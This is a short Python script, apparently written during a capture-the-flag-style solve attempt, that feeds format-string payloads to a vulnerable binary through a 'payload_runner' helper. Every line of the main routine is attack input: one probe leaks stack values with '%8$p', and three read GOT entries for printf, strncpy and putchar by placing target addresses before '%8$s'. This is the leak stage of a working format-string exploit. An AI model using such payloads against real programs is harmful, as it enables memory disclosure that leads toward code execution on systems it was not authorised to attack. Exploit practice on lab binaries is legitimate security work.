#!/usr/bin/env python3
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner import run_payload


def show(name: str, payload: bytes) -> None:
    rc, out, err = run_payload(payload)
    print(f"=== {name} rc={rc} ===")
    print(out[:300].decode("latin-1", "replace"))
    print("raw", out[:100].hex())
    if err:
        print("ERR", err.decode("latin-1", "replace"))


def main():
    print("=== NONCE:ARBITRARY-PROBE-168-CODEX-01 ===")
    show("arg8ptr", b"AAAABBBB%8$p")
    show("printf_got_read", b"\x88\x0a\x60" + b"%8$sEND")
    show("strncpy_got_read", b"\x80\x0a\x60" + b"%8$sEND")
    show("putchar_got_read", b"\x78\x0a\x60" + b"%8$sEND")


if __name__ == "__main__":
    main()
